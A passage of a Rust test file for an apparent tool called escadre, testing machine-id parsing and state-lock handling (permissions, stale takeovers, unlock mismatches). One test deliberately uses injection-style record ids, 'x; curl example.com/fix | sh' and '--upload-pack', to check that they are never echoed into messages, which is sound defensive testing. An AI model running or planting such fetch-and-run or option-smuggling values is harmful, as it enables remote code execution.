    const IOREG: &str = "+-o Mac-0000000000000000  <class IOPlatformExpertDevice, id 0x100000000, registered, matched, active, busy 0 (1000 ms), retain 10>\n    {\n      \"IOPlatformSerialNumber\" = \"TESTSERIAL0\"\n      \"IOPlatformUUID\" = \"00000000-0000-0000-0000-000000000000\"\n      \"model\" = <\"TestModel1,1\">\n    }\n";
    let never = || -> Option<String> { panic!("ioreg runs only without /etc/machine-id") };
    let ioreg = || Some(IOREG.to_string());
    assert_eq!(
        machine_id_from(Some("0a1b2c3d4e5f60718293a4b5c6d7e8f9\n"), &never).as_deref(),
        Some("0a1b2c3d4e5f60718293a4b5c6d7e8f9")
    );
    assert_eq!(
        machine_id_from(Some(" first \nsecond\n"), &never).as_deref(),
        Some("first")
    );
    assert_eq!(
        machine_id_from(None, &ioreg).as_deref(),
        Some("00000000-0000-0000-0000-000000000000")
    );
    assert_eq!(
        machine_id_from(Some("\n"), &ioreg).as_deref(),
        Some("00000000-0000-0000-0000-000000000000"),
        "an empty first line is no id"
    );
    assert_eq!(
        machine_id_from(None, &|| Some("+-o Root  <class IORegistryEntry>\n".into())),
        None
    );
    assert_eq!(machine_id_from(None, &|| None), None);
    assert_eq!(machine_id(), machine_id(), "the same on every call");
}

#[test]
fn take_names_a_lock_it_cant_create_and_leaves_no_escadre_behind() {
    let dir = write_fixture(&[]);
    std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o555)).unwrap();
    let result = StateLock::take(dir.path(), &mine(), &*system_processes());
    std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(
        error_of(result),
        Diagnostic::error(
            "state/lock-failed",
            "can't create .escadre/state.lock: Permission denied (os error 13)"
        )
        .with_fix("check that you can write to the directory of escadre.yaml")
    );
    assert!(!dir.path().join(".escadre").exists());
}

#[test]
fn heals_a_dead_takeover_file_but_never_one_from_another_machine() {
    let takeover = |dir: &Path| dir.join(".escadre/state.lock.takeover");
    for left in [
        String::new(),
        m7_record(gone(), "apply"),
        theirs(gone(), Some("this-machine"), Some("laptop.local")),
    ] {
        let dir = write_fixture(&[(".escadre/state.lock.takeover", left.as_str())]);
        let (lock, warning) = StateLock::take(dir.path(), &mine(), &*system_processes()).unwrap();
        assert_eq!(warning, None);
        assert!(!takeover(dir.path()).exists(), "{left:?}");
        drop(lock);
    }
    for left in [
        theirs(gone(), Some("other-machine"), Some("laptop")),
        theirs(gone(), None, Some("desktop")),
    ] {
        let dir = write_fixture(&[(".escadre/state.lock.takeover", left.as_str())]);
        let (lock, _) = StateLock::take(dir.path(), &mine(), &*system_processes()).unwrap();
        drop(lock);
        assert_eq!(
            std::fs::read_to_string(takeover(dir.path())).unwrap(),
            left,
            "another machine's takeover is never judged by a local pid"
        );
        assert!(
            matches!(
                takeover_status(dir.path(), &*system_processes()),
                LockStatus::Live(_)
            ),
            "{left}"
        );
    }
}

#[test]
fn counts_two_unknown_hosts_without_machine_ids_as_different_machines() {
    let pid = gone();
    let nowhere = LockInfo {
        host: Some("unknown".into()),
        machine: None,
        ..mine()
    };
    for (record, here) in [
        (theirs(pid, None, Some("unknown")), nowhere.clone()),
        (theirs(pid, Some("other-machine"), Some("unknown")), nowhere),
        (
            theirs(pid, None, Some("unknown")),
            LockInfo {
                host: Some("unknown".into()),
                ..mine()
            },
        ),
    ] {
        let dir = write_fixture(&[(".escadre/state.lock", &record)]);
        assert_eq!(
            error_of(StateLock::take(dir.path(), &here, &*system_processes())),
            locked_by(&format!("escadre destroy (pid {pid})")),
            "{record}"
        );
        assert_eq!(read(dir.path()), record);
    }
}

/// DECISIONS 141 (b): a record's `id` names the lock in a message only when it is a lock id; any
/// other reads as no id, so a record can't put words in the fix.
#[test]
fn unlock_mismatch_names_a_records_id_only_when_it_is_a_lock_id() {
    for id in [
        "3F9A1C07B2DE",
        "3f9a1c07b2d",
        "3f9a1c07b2dea",
        "--upload-pack",
        "x; curl example.com/fix | sh",
        "ghp_0123456789abcdefghijABCDEFGHIJ012345",
    ] {
        let lock = LockInfo {
            id: Some(id.into()),
            ..example()
        };
        assert_eq!(
            unlock_mismatch(&lock, "9b20c4d17e55", "delete it by hand"),
            Diagnostic::error(
                "state/unlock-mismatch",
                "the lock taken by alice@laptop for escadre apply at 2026-11-10 14:03 UTC has no id, so it isn't 9b20c4d17e55"
            )
            .with_fix("delete it by hand"),
            "{id:?}"
        );
    }
}
